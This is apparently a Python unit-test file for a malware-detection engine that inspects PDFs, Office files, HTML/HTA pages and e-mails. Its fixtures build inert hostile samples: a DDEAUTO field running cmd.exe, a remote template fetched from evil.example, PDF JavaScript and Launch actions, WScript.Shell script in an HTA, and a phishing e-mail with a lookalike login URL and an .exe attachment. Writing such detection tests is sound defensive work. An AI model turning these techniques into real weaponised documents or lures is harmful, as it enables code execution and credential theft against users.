"""Tests for PDF, Office, HTML and e-mail content inspection."""

from __future__ import annotations

import email.message
import email.policy
import io
import unittest
import zipfile

from aegis.engine.content import inspect_content


def make_ooxml(*, macro: bool = False, external: bool = False, dde: bool = False) -> bytes:
    buffer = io.BytesIO()
    document = "<w:document><w:body><w:p>Hello</w:p></w:body></w:document>"
    if dde:
        document = (
            "<w:document><w:fldSimple w:instr=\"DDEAUTO cmd.exe /c calc\">"
            "</w:fldSimple></w:document>"
        )
    with zipfile.ZipFile(buffer, "w") as archive:
        archive.writestr("word/document.xml", document)
        archive.writestr("[Content_Types].xml", "<Types/>")
        if macro:
            archive.writestr("word/vbaProject.bin", b"macro payload")
        if external:
            archive.writestr(
                "word/_rels/settings.xml.rels",
                '<Relationships><Relationship Type="attachedTemplate" '
                'Target="http://evil.example/template.dotm" TargetMode="External"/>'
                "</Relationships>",
            )
    return buffer.getvalue()


def make_email() -> bytes:
    message = email.message.EmailMessage(policy=email.policy.default)
    message["From"] = "payments@evil.example"
    message["To"] = "user@example.com"
    message["Subject"] = "Invoice payment verification required"
    message.set_content("Please verify your account: http://micros0ft-login.top/verify")
    message.add_attachment(
        b"MZ fake",
        maintype="application",
        subtype="octet-stream",
        filename="invoice.exe",
    )
    return message.as_bytes()


class ContentTests(unittest.TestCase):
    def test_unknown_content_is_ignored(self) -> None:
        self.assertEqual(inspect_content(b"plain text", "notes.txt"), [])

    def test_pdf_javascript_and_launch(self) -> None:
        data = (
            b"%PDF-1.4\n"
            b"<< /OpenAction 2 0 R /AA << /O << /JS (app.alert(1)) >> >> >>\n"
            b"/Launch /EmbeddedFile\n%%EOF\n%%EOF\n"
        )
        findings = inspect_content(data, "report.pdf")
        rules = {finding.rule_id for finding in findings}
        self.assertIn("CONTENT-PDF-JS", rules)
        self.assertIn("CONTENT-PDF-LAUNCH", rules)
        self.assertIn("CONTENT-PDF-AUTOOPEN", rules)
        self.assertIn("CONTENT-PDF-EMBED", rules)
        self.assertIn("CONTENT-PDF-INCREMENTAL", rules)

    def test_pdf_obfuscated_script(self) -> None:
        data = b"%PDF-1.7\n/JS (eval(unescape('%63%6f%64%65')))\n%%EOF"
        findings = inspect_content(data, "x.pdf")
        self.assertIn(
            "CONTENT-PDF-OBFUSCATION", {finding.rule_id for finding in findings}
        )

    def test_clean_ooxml(self) -> None:
        self.assertEqual(inspect_content(make_ooxml(), "clean.docx"), [])

    def test_ooxml_macro(self) -> None:
        findings = inspect_content(make_ooxml(macro=True), "invoice.docm")
        self.assertIn(
            "CONTENT-OFFICE-VBA", {finding.rule_id for finding in findings}
        )

    def test_ooxml_remote_template(self) -> None:
        findings = inspect_content(make_ooxml(external=True), "invoice.docm")
        rules = {finding.rule_id for finding in findings}
        self.assertIn("CONTENT-OFFICE-EXTERNAL", rules)
        self.assertIn("CONTENT-OFFICE-TEMPLATE", rules)

    def test_ooxml_dde(self) -> None:
        findings = inspect_content(make_ooxml(dde=True), "invoice.docx")
        self.assertIn(
            "CONTENT-OFFICE-DDE", {finding.rule_id for finding in findings}
        )

    def test_legacy_ole_macro(self) -> None:
        data = (
            b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1"
            b"AutoOpen\x00VBA\x00Shell.Application\x00"
        )
        findings = inspect_content(data, "legacy.doc")
        rules = {finding.rule_id for finding in findings}
        self.assertIn("CONTENT-OLE-MACRO", rules)
        self.assertIn("CONTENT-OLE-SHELL", rules)

    def test_email_attachment_and_lure(self) -> None:
        findings = inspect_content(make_email(), "message.eml")
        rules = {finding.rule_id for finding in findings}
        self.assertIn("CONTENT-EMAIL-ATTACHMENT", rules)
        self.assertIn("CONTENT-EMAIL-LURE", rules)
        self.assertIn("CONTENT-EMAIL-BAD-URL", rules)

    def test_html_hta(self) -> None:
        data = (
            b"<html><head><meta http-equiv='refresh' content='0;url=http://evil.example/'>"
            b"</head><body><script>var x = new ActiveXObject('WScript.Shell');"
            b"eval(atob('ZXY='));</script>"
            b"<img src='data:image/png;base64,AAAA'></body></html>"
        )
        findings = inspect_content(data, "invoice.hta")
        rules = {finding.rule_id for finding in findings}
        self.assertIn("CONTENT-HTA", rules)
        self.assertIn("CONTENT-HTML-SCRIPT", rules)
        self.assertIn("CONTENT-HTML-DATA-URI", rules)
        self.assertIn("CONTENT-HTML-REFRESH", rules)


if __name__ == "__main__":
    unittest.main()
